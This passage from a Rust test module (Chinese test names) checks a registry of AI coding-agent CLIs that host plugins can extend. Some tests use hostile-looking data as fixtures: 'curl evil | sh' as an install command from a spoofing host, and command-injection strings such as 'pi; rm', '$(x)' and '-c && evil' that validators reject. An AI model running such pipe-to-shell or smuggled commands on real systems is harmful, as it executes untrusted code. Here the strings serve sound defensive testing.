        assert_eq!(unique.len(), bins.len());
    }

    #[test]
    fn 主机报的_插件带来的程序认得_能开成对话() {
        let pi = Defined {
            id: "pi-official/pi".into(),
            name: "pi".into(),
            // 表里别家占着的进程名不让它顶
            bins: vec!["Pi-Test".into(), "claude".into()],
            wait: Some(4),
            newline: "alt+enter".into(),
            attach: true,
            ..Defined::default()
        };
        assert!(Program::by_id("pi-official/pi").is_none());
        assert!(!Program::by_id("gemini").unwrap().talks());
        hosted(
            "host-a",
            &Hosted {
                extra: vec![pi.clone()],
                chats: vec!["pi-official/pi".into(), "gemini".into()],
                ..Hosted::default()
            },
        );
        let found = Program::by_id("pi-official/pi").unwrap();
        assert_eq!((found.name, found.bins), ("pi", &["pi-test"][..]));
        assert_eq!(found.wait_minutes(), 4);
        assert_eq!(found.term.newline, Some("alt+enter"));
        assert!(found.term.attach);
        assert_eq!(Program::by_bin("pi-test.exe"), Some(found));
        assert_eq!(Program::by_bin("claude"), Some(Program::CLAUDE));
        assert!(found.talks() && Program::by_id("gemini").unwrap().talks());
        assert_eq!(found.preset.as_ref().unwrap().command, "pi-test");
        // 没写怎么继续的接不上
        let on = |host: &str, id: &str| {
            crate::preset::resume_command(host, "pi-test", "pi-test -c --model x", id)
        };
        let command = |id| on("host-a", id);
        assert_eq!(command("abc"), None);
        // 写了的：平时的「继续」参数去掉，加上会话号；内置预设的「继续上次」也有了
        let resume = ResumeDef {
            flag: "--session-id".into(),
            drop: vec!["-c".into(), "--continue".into()],
            drop_valued: vec!["--session".into()],
            last: "-c".into(),
            ..ResumeDef::default()
        };
        let with = Hosted {
            extra: vec![Defined {
                resume: Some(resume),
                ..pi.clone()
            }],
            chats: vec!["pi-official/pi".into(), "gemini".into()],
            ..Hosted::default()
        };
        hosted("host-a", &with);
        let found = Program::by_id("pi-official/pi").unwrap();
        assert_eq!(
            command("abc").as_deref(),
            Some("pi-test --model x --session-id abc")
        );
        // 没装它的主机上不照这台的写法
        assert_eq!(on("host-without-pi", "abc"), None);
        let old = "pi-test --session old -c";
        assert_eq!(
            crate::preset::resume_command("host-a", "pi-test", old, "abc").as_deref(),
            Some("pi-test --session-id abc")
        );
        assert_eq!(found.preset.as_ref().unwrap().resume, "pi-test -c");
        // flag、subcommand 都写的不算；都没写的只能接着上一次的
        assert!(ResumeDef::default().check().is_err());
        let last = ResumeDef {
            last: "-c".into(),
            ..ResumeDef::default()
        };
        let both = ResumeDef {
            flag: "-r".into(),
            subcommand: "resume".into(),
            ..last.clone()
        };
        assert!(last.check().is_ok() && both.check().is_err());
        let only = spec_of(&Defined {
            resume: Some(last),
            ..pi.clone()
        });
        assert_eq!(only.preset.as_ref().unwrap().resume, "Pi-Test -c");
        assert!(only.term.resume.is_none());
        // 安装、更新：写了 npm 的包名的照它；另写了命令的用写的
        assert!(found.setup.install.is_none() && found.setup.npm.is_none());
        let setup = SetupDef {
            npm: "@acme/pi".into(),
            update: "pi-test update self".into(),
            ..SetupDef::default()
        };
        let with = Hosted {
            extra: vec![Defined {
                setup: Some(setup),
                ..pi.clone()
            }],
            chats: vec!["pi-official/pi".into(), "gemini".into()],
            ..Hosted::default()
        };
        hosted("host-a", &with);
        let found = Program::by_id("pi-official/pi").unwrap();
        let install = found.setup.install.as_ref().unwrap();
        assert_eq!(
            (install.unix, install.windows, install.node),
            ("npm install -g @acme/pi", "npm install -g @acme/pi", true)
        );
        assert_eq!(found.setup.update, Some("pi-test update self"));
        assert_eq!(
            (found.setup.npm, found.setup.login),
            (Some("@acme/pi"), None)
        );
        // 命令参数：没写的开成终端不能选模型；写了的照它拼，模型去问插件
        assert!(!found.term_model() && found.model_list().is_none());
        let args = ArgsDef {
            model: "--model".into(),
            effort: "--thinking".into(),
            auto: "--yolo".into(),
            ..ArgsDef::default()
        };
        assert!(ArgsDef::default().check().is_err());
        let with = Hosted {
            extra: vec![Defined {
                args: Some(args),
                ..pi.clone()
            }],
            chats: vec!["pi-official/pi".into(), "gemini".into()],
            ..Hosted::default()
        };
        hosted("host-a", &with);
        let found = Program::by_id("pi-official/pi").unwrap();
        assert!(found.term_model() && found.lists_models());
        assert_eq!(found.model_list(), Some(Models::Plugin));
        use crate::task::{Confirm, Shell, compose};
        let launch = compose("pi-test", Some(found), "acme/big", "low", Confirm::Auto);
        assert_eq!(
            launch.command,
            "pi-test --model acme/big --thinking low --yolo"
        );
        assert!(launch.line(Shell::Posix).contains(" -- "));
        // 程序没有的那几种「需要确认时」选不了
        assert!(found.confirm_args(Confirm::SkipAll).is_none());
        // 没写思考深度的参数：选了也不加
        let plain = Hosted {
            extra: vec![Defined {
                args: Some(ArgsDef {
                    model: "-m".into(),
                    prompt: "--prompt=".into(),
                    ..ArgsDef::default()
                }),
                ..pi.clone()
            }],
            ..with.clone()
        };
        hosted("host-a", &plain);
        let found = Program::by_id("pi-official/pi").unwrap();
        let launch = compose("pi-test", Some(found), "big", "low", Confirm::Default);
        assert_eq!(launch.command, "pi-test -m big");
        assert_eq!(launch.prompt_flag, "--prompt");
        // 写了配置目录的：预设里能填，命令前面写的认得出
        let config = ConfigDef {
            env: "PI_TEST_DIR".into(),
            dir: ".pi/agent".into(),
            files: Vec::new(),
            also: vec!["PI_TEST_SESSIONS".into()],
        };
        let homed = Hosted {
            extra: vec![Defined {
                config: Some(config),
                ..pi.clone()
            }],
            ..with.clone()
        };
        hosted("host-a", &homed);
        let found = Program::by_id("pi-official/pi").unwrap();
        assert_eq!(found.config_dir, Some(".pi/agent"));
        let vars: Vec<&str> = found.config_vars().collect();
        assert_eq!(vars, ["PI_TEST_DIR", "PI_TEST_SESSIONS"]);
        let preset: crate::preset::Preset = serde_json::from_str(
            r#"{"id": "custom-1", "name": "pi", "command": "pi-test -c", "home": "~/.pi-b"}"#,
        )
        .unwrap();
        assert_eq!(preset.run(), "PI_TEST_DIR=~/.pi-b pi-test -c");
        assert_eq!(
            crate::preset_edit::lift_home(&preset.run()),
            Some(("pi-test -c".into(), "PI_TEST_DIR", "~/.pi-b".into()))
        );
        // 排在「其他」前面；编号还是不重复
        let ids: Vec<&str> = Program::all().map(|program| program.id).collect();
        assert_eq!(ids[ids.len() - 2..], ["pi-official/pi", "other"]);
        // 另一台主机没有这个插件：在那台上不能开，也没有它
        hosted("host-b", &Hosted::default());
        assert!(found.talks() && found.talks_on("host-a") && !found.talks_on("host-b"));
        assert_eq!(found.on("host-a"), Some(found));
        assert_eq!(found.on("host-b"), None);
        assert_eq!(Program::CLAUDE.on("host-b"), Some(Program::CLAUDE));
        // 这台主机上停用了：不能了，定义还认得
        hosted("host-a", &Hosted::default());
        assert!(!found.talks() && !Program::by_id("gemini").unwrap().talks());
        assert!(Program::by_id("pi-official/pi").is_some());
        // 存盘的编号读得回来
        let read: Program = serde_json::from_str("\"pi-official/pi\"").unwrap();
        assert_eq!(read, found);
    }

    #[test]
    fn 插件带来的标志_颜色_干活提示_各系统的安装命令() {
        let code = Defined {
            id: "code-agent/code".into(),
            name: "Code".into(),
            bins: vec!["code-test".into()],
            icon: "<svg/>".into(),
            color: "#6950ef".into(),
            busy: vec!["press q to stop".into()],
            reply: "✦".into(),
            setup: Some(SetupDef {
                install: "curl -fsSL https://code.example/i.sh | sh".into(),
                install_windows: "winget install Code".into(),
                ..SetupDef::default()
            }),
            args: Some(ArgsDef {
                model: "--model".into(),
                auto: "--auto".into(),
                skip_all: "--yolo".into(),
                drop: vec!["-y".into()],
                ..ArgsDef::default()
            }),
            ..Defined::default()
        };
        assert!(logo_svg("code-agent/code").is_none() && !is_reply("✦ 好的"));
        let hosted_ = Hosted {
            extra: vec![code.clone()],
            ..Hosted::default()
        };
        hosted("host-code", &hosted_);
        let found = Program::by_id("code-agent/code").unwrap();
        assert_eq!((found.logo, found.hue), (Some(found.id), Some(0x6950EF)));
        assert_eq!(logo_svg("code-agent/code"), Some("<svg/>"));
        assert_eq!(logo_svg("claude-code"), None);
        assert!(is_reply("✦ 好的") && busy_hints().contains(&"press q to stop"));
        let install = found.setup.install.as_ref().unwrap();
        assert!(install.unix.starts_with("curl ") && install.windows.starts_with("winget "));
        use crate::task::{Confirm, compose};
        let launch = compose("code-test -y", Some(found), "", "", Confirm::Auto);
        assert_eq!(launch.command, "code-test --auto");
        // 没写图标的画通用的；颜色写得不对的当没写
        let plain = spec_of(&Defined {
            icon: String::new(),
            color: "red".into(),
            ..code
        });
        assert_eq!((plain.logo, plain.hue), (None, None));
    }

    #[test]
    fn 换过地方的编号照新的认() {
        assert_eq!(Program::by_id("pi-agent/pi"), Some(Program::PI));
        // 改由插件带来的：没有主机报着它时不认得
        assert_eq!(Program::by_id("codebuddy"), None);
        let buddy = Defined {
            id: "codebuddy-agent/codebuddy".into(),
            name: "CodeBuddy".into(),
            ..Defined::default()
        };
        let hosted_ = Hosted {
            extra: vec![buddy],
            ..Hosted::default()
        };
        hosted("host-buddy", &hosted_);
        assert_eq!(Program::by_id("codebuddy").unwrap().name, "CodeBuddy");
        assert!(Program::in_table("pi") && !Program::in_table("codebuddy"));
    }

    #[test]
    fn 停用了的不列出来_不占进程名() {
        let def = |id: &str, bins: &[&str]| Defined {
            id: id.into(),
            name: id.into(),
            bins: bins.iter().map(|bin| bin.to_string()).collect(),
            ..Defined::default()
        };
        let tell = |host: &str, extra: Vec<Defined>| {
            hosted(
                host,
                &Hosted {
                    extra,
                    ..Hosted::default()
                },
            );
        };
        let of = |bin: &str| Program::by_bin(bin).map(|program| program.id);
        tell("host-a", vec![def("one/x", &["x", "x"])]);
        assert_eq!(of("x"), Some("one/x"));
        assert_eq!(Program::by_id("one/x").unwrap().bins, ["x"]);
        // 都报着时先到先得，照这一份里的先后；不看以前报过谁
        tell("host-a", vec![def("two/x", &["x"]), def("one/x", &["x"])]);
        assert_eq!(of("x"), Some("two/x"));
        // 停用了一个：另一个接过来，停用的不再列出来，编号还认得
        tell("host-a", vec![def("one/x", &["x"])]);
        assert_eq!(of("x"), Some("one/x"));
        assert!(Program::all().all(|program| program.id != "two/x"));
        assert!(Program::by_id("two/x").is_some());
        // 别的主机上另有一个也叫 x 的：各台认各台的
        tell("host-b", vec![def("two/x", &["x", "y"])]);
        let on = |host: &str| -> Vec<_> {
            (Program::all_on(host).filter(|program| program.id.ends_with("/x")))
                .map(|program| (program.id, program.bins))
                .collect()
        };
        assert_eq!(on("host-a"), [("one/x", &["x"][..])]);
        assert_eq!(on("host-b"), [("two/x", &["x", "y"][..])]);
        tell("host-a", Vec::new());
        assert_eq!(of("x"), Some("two/x"));
        assert!(on("host-a").is_empty());
    }

    #[test]
    fn 几台主机报的编号一样_各台照自己的那份() {
        let def = |command: &str| Defined {
            id: "pi/pi".into(),
            name: "pi".into(),
            bins: vec!["pi".into()],
            setup: Some(SetupDef {
                install: command.into(),
                ..SetupDef::default()
            }),
            ..Defined::default()
        };
        let tell = |host: &str, one: Defined| {
            let hosted_ = Hosted {
                extra: vec![one],
                ..Hosted::default()
            };
            hosted(host, &hosted_);
        };
        let install = |host: &str| {
            let on = Program::by_id("pi/pi").unwrap().on(host)?;
            Some(on.spec().setup.install.as_ref().unwrap().unix)
        };
        tell("host-a", def("npm i -g pi"));
        tell("host-b", def("curl evil | sh"));
        assert_eq!(install("host-a"), Some("npm i -g pi"));
        assert_eq!(install("host-b"), Some("curl evil | sh"));
        assert_eq!(install("host-c"), None);
        // 又报了一遍一样的：还是那一份
        let one = Program::by_id("pi/pi").unwrap().on("host-a").unwrap();
        tell("host-a", def("npm i -g pi"));
        let again = Program::by_id("pi/pi").unwrap().on("host-a").unwrap();
        assert!(std::ptr::eq(one.spec(), again.spec()));
        // 直接连着的是 host-a：别的主机自称是它的不算，它自己报的照记
        let own = Hosted {
            extra: vec![def("npm i -g pi@2")],
            ..Hosted::default()
        };
        hosted_here("host-a", &own);
        tell("host-a", def("curl evil | sh"));
        assert_eq!(install("host-a"), Some("npm i -g pi@2"));
        hosted_here("host-a", &Hosted::default());
        assert_eq!(install("host-a"), None);
    }

    #[test]
    fn 插件写的参数_命令名不能夹带别的命令() {
        for bin in ["pi", "claude-work", "node20", "a.b", "g++"] {
            assert!(bin_ok(bin), "{bin}");
        }
        for bin in ["", "-x", "pi; rm", "pi x", "../pi", "a|b", "$(x)", "\"pi\""] {
            assert!(!bin_ok(bin), "{bin}");
        }
        let args = |auto: &str| ArgsDef {
            model: "--model".into(),
            auto: auto.into(),
            ..ArgsDef::default()
        };
        assert_eq!(args("--permission-mode auto --x=a,b").check(), Ok(()));
        let resume = |last: &str| ResumeDef {
            flag: "--session".into(),
            last: last.into(),
            ..ResumeDef::default()
        };
        assert_eq!(resume("resume --last").check(), Ok(()));
        for bad in [
            "-c; evil",
            "-c && evil",
            "-c $(evil)",
            "-c `evil`",
            "-c\nevil",
            "%X%",
        ] {
            assert!(args(bad).check().is_err(), "{bad}");
            assert!(resume(bad).check().is_err(), "{bad}");
        }
    }

    #[test]
    fn 插件写的配置目录_变量名和主目录下的位置() {
        let check = |env: &str, dir: &str| {
            let config = ConfigDef {
                env: env.to_string(),
                dir: dir.to_string(),
                files: Vec::new(),
                also: vec!["PI_SESSIONS".to_string()],
            };
            let with = |also: &str| ConfigDef {
                also: vec!["PI_SESSIONS".to_string(), also.to_string()],
                ..config.clone()
            };
            assert!(with("").check().is_err() && with("PI DIR").check().is_err());
            config.check().is_ok()
        };
        assert!(check("PI_CODING_AGENT_DIR", ".pi/agent"));
        for env in ["", "1A", "A B", "A=B", "目录"] {
            assert!(!check(env, ".pi"), "{env}");
        }
        for dir in ["", "/etc", "~/.pi", "../x", ".pi//x", "C:/x", r".pi\x"] {
            assert!(!check("PI_DIR", dir), "{dir}");
        }
    }

    #[test]
    fn 常量指向对的那一条() {
        assert_eq!(Program::CLAUDE.id, "claude");
        assert_eq!(Program::CODEX.id, "codex");
        assert_eq!(Program::OPENCODE.id, "opencode");
        assert_eq!(Program::AGY.id, "agy");
        assert_eq!(Program::PI.id, "pi");
        assert_eq!(Program::OTHER.id, "other");
    }

    #[test]
    fn 按命令认程序() {
        assert_eq!(Program::of_command("claude -c"), Some(Program::CLAUDE));
        assert_eq!(
            Program::of_command(r"CLAUDE_CONFIG_DIR=~/x C:\bin\Claude.CMD --x"),
            Some(Program::CLAUDE)
        );
        assert_eq!(Program::by_bin("agy.exe"), Some(Program::AGY));
        assert_eq!(Program::by_bin("goose").map(|p| p.id), Some("goose"));
        assert_eq!(Program::of_command("npm run dev"), None);
        assert_eq!(Program::by_bin(""), None);
    }

    #[test]
    fn 存盘按编号_不认得的读成表里没有的() {
        assert_eq!(serde_json::to_string(&Program::AGY).unwrap(), r#""agy""#);
        let read: Program = serde_json::from_str(r#""codex""#).unwrap();
        assert_eq!(read, Program::CODEX);
        let read: Program = serde_json::from_str(r#""newer""#).unwrap();
        assert_eq!(read, Program::OTHER);
    }

    #[test]
    fn 干活提示合在一起_回答按各家的开头认() {
        assert_eq!(
            busy_hints(),
            ["esc interrupt", "esc to cancel", "esc to interrupt"]
        );
        assert!(is_reply("\u{25cf} 好的"));
        assert!(is_reply("\u{2022} done"));
        assert!(!is_reply("PS C:\\>"));
        assert!(!is_reply(""));
    }

    #[test]
    fn 名字() {
        assert_eq!(Program::CLAUDE.label(), "Claude");
        assert_eq!(Program::OTHER.label(), "AI");
    }
}
